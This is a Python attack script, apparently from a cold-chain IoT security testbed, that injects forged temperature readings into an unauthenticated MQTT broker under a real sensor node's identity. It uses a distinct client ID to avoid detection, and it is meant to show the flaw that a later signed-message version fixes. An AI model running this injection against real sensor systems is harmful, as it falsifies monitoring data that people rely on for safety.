"""Attacco FDI (False Data Injection), v0: pubblica una misura falsa a nome di un nodo vero.

    python attacks/fdi_inject.py --node esp32-01 --temp 12.0
    python attacks/fdi_inject.py --node esp32-01 --temp 12.0 --count 5 --interval 1

Variabili d'ambiente (le stesse del listener):
    MQTT_HOST  (default localhost)   MQTT_PORT  (default 1883)

L'attaccante conosce solo ciò che passa in rete: topic e formato del payload,
che ha letto con un mosquitto_sub. Per questo lo script non importa niente dal
gateway: costruisce da solo gli stessi byte del firmware.
    coldchain/<node>/measure   {"v":0,"node":"<node>","temp":12.00}
In v0 il broker non chiede credenziali e il gateway non verifica chi ha scritto il
messaggio, quindi la misura falsa finisce nel DB come se fosse vera.
Dalla v1 (firma) lo stesso attacco deve essere rifiutato.
"""
from __future__ import annotations

import argparse
import logging
import math
import os
import re
import sys
import time

import paho.mqtt.client as mqtt

TOPIC_TEMPLATE = "coldchain/{node}/measure"
NODE_RE = re.compile(r"[a-z0-9-]{1,32}")
PUBLISH_TIMEOUT = 5  # secondi di attesa perché il messaggio lasci davvero il client

log = logging.getLogger("fdi_inject")


def build_payload(node: str, temp: float) -> bytes:
    """Gli stessi byte dello snprintf del firmware: una riga, senza spazi, 2 decimali."""
    return f'{{"v":0,"node":"{node}","temp":{temp:.2f}}}'.encode("ascii")


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description="Attacco FDI: inietta misure false (v0)")
    p.add_argument("--node", default="esp32-01", help="nodo da impersonare (default esp32-01)")
    p.add_argument("--temp", type=float, default=12.0, help="temperatura falsa (default 12.0)")
    p.add_argument("--count", type=int, default=1, help="quanti messaggi falsi (default 1)")
    p.add_argument("--interval", type=float, default=1.0, help="secondi tra due messaggi (default 1)")
    args = p.parse_args()

    if NODE_RE.fullmatch(args.node) is None:
        p.error("--node: solo [a-z0-9-], da 1 a 32 caratteri")
    if not math.isfinite(args.temp):
        p.error("--temp deve essere un numero finito")
    if args.count < 1:
        p.error("--count deve essere almeno 1")
    if args.interval < 0:
        p.error("--interval non può essere negativo")
    return args


def main() -> int:
    logging.basicConfig(level=logging.INFO,
                        format="%(asctime)s %(levelname)-7s %(message)s",
                        datefmt="%H:%M:%S")
    args = parse_args()

    host = os.environ.get("MQTT_HOST", "localhost")
    port = int(os.environ.get("MQTT_PORT", "1883"))
    topic = TOPIC_TEMPLATE.format(node=args.node)
    payload = build_payload(args.node, args.temp)

    # Id diverso da quello del nodo vero: con lo stesso id il broker butterebbe
    # fuori l'ESP32, e l'attacco si noterebbe subito.
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                         client_id=f"fdi-{os.getpid()}")
    try:
        client.connect(host, port, keepalive=30)
    except OSError as e:
        log.error("broker %s:%d non raggiungibile (%s): è avviato docker compose?", host, port, e)
        return 1

    # Il thread di rete serve perché i messaggi partano davvero prima di disconnettersi.
    client.loop_start()
    sent = 0
    try:
        for i in range(args.count):
            info = client.publish(topic, payload, qos=0, retain=False)
            # Con rc di errore wait_for_publish solleva RuntimeError: si controlla prima.
            if info.rc == mqtt.MQTT_ERR_SUCCESS:
                info.wait_for_publish(timeout=PUBLISH_TIMEOUT)
            if info.rc == mqtt.MQTT_ERR_SUCCESS and info.is_published():
                sent += 1
                log.info("INJECTED %s %s", topic, payload.decode("ascii"))
            else:
                log.warning("publish non riuscito (%s)", mqtt.error_string(info.rc))
            if i < args.count - 1:
                time.sleep(args.interval)
    except KeyboardInterrupt:
        log.info("interrotto dall'utente")
    finally:
        client.disconnect()
        client.loop_stop()
        log.info("iniettati %d messaggi falsi su %d", sent, args.count)
    return 0 if sent == args.count else 1


if __name__ == "__main__":
    sys.exit(main())
